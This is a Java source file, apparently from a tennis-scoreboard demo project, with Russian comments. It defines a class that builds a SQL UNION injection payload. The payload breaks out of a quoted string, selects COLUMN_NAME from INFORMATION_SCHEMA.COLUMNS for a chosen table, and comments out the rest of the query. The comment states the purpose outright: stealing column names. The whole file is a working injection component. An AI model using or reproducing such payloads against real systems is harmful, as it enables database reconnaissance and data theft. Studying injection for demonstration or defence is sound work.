package io.tennis_scoreboard.demo.payload;

/**
 * Формирует "полезную нагрузку" для `UNION`-инъекции, нацеленной на кражу имён столбцов.
 */
public class ColumnDiscoveryPayload extends UnionInjectionPayload {

    private final String tableName;

    public ColumnDiscoveryPayload(int columnCount, String tableName) {
        super(columnCount);
        this.tableName = tableName;
    }

    @Override
    public String get() {
        // Формируем плейсхолдеры для нужного числа колонок.
        // Данные извлекаем во 2-й столбец.
        String unionSelect = "NULL, COLUMN_NAME" + ", NULL".repeat(Math.max(0, columnCount - 2));
        String escapedTableName = tableName.replace("'", "''");

        return String.format(
                "dummy' UNION SELECT %s FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_NAME = '%s' -- ",
                unionSelect,
                escapedTableName
        );
    }
}
